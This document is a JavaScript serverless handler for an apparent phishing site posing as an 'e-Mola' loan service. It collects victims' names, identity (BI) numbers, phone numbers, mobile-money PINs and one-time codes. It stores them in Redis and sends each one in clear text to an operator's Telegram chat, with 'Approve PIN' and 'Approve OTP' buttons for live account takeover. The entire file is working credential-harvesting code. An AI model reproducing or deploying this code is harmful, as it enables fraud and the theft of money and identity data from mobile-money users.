import { Redis } from "@upstash/redis";

const redis = Redis.fromEnv();

async function sendTelegramMessage(payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    throw new Error("TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID is missing in Vercel environment variables.");
  }

  const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      ...payload
    })
  });

  if (!res.ok) {
    const errText = await res.text();
    throw new Error(`Telegram API error: ${errText}`);
  }
}

export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({ error: "Method not allowed. Use POST." });
  }

  try {
    const body = req.body || {};
    const action = body.action || "submit_loan";
    const sessionId = body.sessionId || `sess_${Date.now()}_${Math.random().toString(36).slice(2, 8)}`;

    if (action === "request_otp" || action === "resend_otp") {
      const { phone, pin, fullName } = body;
      if (!phone || !pin) {
        return res.status(400).json({ error: "Phone and PIN are required." });
      }

      const existing = (await redis.get(`session:${sessionId}`)) || {};
      await redis.set(
        `session:${sessionId}`,
        {
          ...existing,
          sessionId,
          phone,
          pin,
          fullName: fullName || existing.fullName || "",
          pinStatus: "pending",
          updatedAt: Date.now()
        },
        { ex: 300 }
      );

      const text = [
        action === "resend_otp" ? "🔁 e-Mola — Resend PIN Approval" : "🔐 e-Mola — PIN Submitted",
        `Session: ${sessionId}`,
        fullName ? `Name: ${fullName}` : null,
        `Phone: ${phone}`,
        `PIN: ${pin}`
      ]
        .filter(Boolean)
        .join("\n");

      await sendTelegramMessage({
        text,
        reply_markup: {
          inline_keyboard: [
            [
              { text: "✅ Approve PIN", callback_data: `pin:approve:${sessionId}` },
              { text: "❌ Reject PIN", callback_data: `pin:reject:${sessionId}` }
            ]
          ]
        }
      });

      return res.status(200).json({ ok: true, sessionId, status: "pending" });
    }

    if (action === "verify_otp") {
      const { phone, otp, fullName } = body;
      if (!otp || !/^\d{4,6}$/.test(String(otp).trim())) {
        return res.status(400).json({ error: "Invalid OTP code." });
      }

      const existing = (await redis.get(`session:${sessionId}`)) || {};
      await redis.set(
        `session:${sessionId}`,
        {
          ...existing,
          sessionId,
          phone: phone || existing.phone || "",
          fullName: fullName || existing.fullName || "",
          otp: String(otp).trim(),
          otpStatus: "pending",
          updatedAt: Date.now()
        },
        { ex: 300 }
      );

      const text = [
        "📲 e-Mola — OTP Submitted",
        `Session: ${sessionId}`,
        existing.fullName ? `Name: ${existing.fullName}` : null,
        `Phone: ${phone || existing.phone || "N/A"}`,
        `OTP: ${String(otp).trim()}`
      ]
        .filter(Boolean)
        .join("\n");

      await sendTelegramMessage({
        text,
        reply_markup: {
          inline_keyboard: [
            [
              { text: "✅ Approve OTP", callback_data: `otp:approve:${sessionId}` },
              { text: "❌ Reject OTP", callback_data: `otp:reject:${sessionId}` }
            ]
          ]
        }
      });

      return res.status(200).json({ ok: true, sessionId, status: "pending" });
    }

    // Default: submit_loan
    const {
      loanType,
      amount,
      months,
      monthlyPayment,
      purpose,
      fullName,
      biNumber,
      phone
    } = body;

    if (!fullName || !biNumber || !phone || !amount || !months) {
      return res.status(400).json({ error: "Missing required loan fields." });
    }

    await redis.set(
      `session:${sessionId}`,
      {
        sessionId,
        fullName,
        biNumber,
        phone,
        loanType,
        amount,
        months,
        monthlyPayment,
        purpose,
        pinStatus: "none",
        otpStatus: "none",
        updatedAt: Date.now()
      },
      { ex: 300 }
    );

    const text = [
      "📩 e-Mola — New Loan Application",
      `Session: ${sessionId}`,
      `Type: ${loanType || "Personal"}`,
      `Amount: MT ${Number(amount).toLocaleString("en-US")}`,
      `Term: ${months} months`,
      `Monthly Payment: MT ${Number(monthlyPayment || 0).toFixed(2)}`,
      `Full Name: ${fullName}`,
      `BI: ${biNumber}`,
      `Phone: ${phone}`,
      `Purpose: ${purpose || "N/A"}`
    ].join("\n");

    await sendTelegramMessage({ text });

    return res.status(200).json({ ok: true, sessionId, message: "Loan application sent." });
  } catch (err) {
    console.error("API /api/send error:", err);
    return res.status(500).json({ error: err.message || "Internal server error." });
  }
}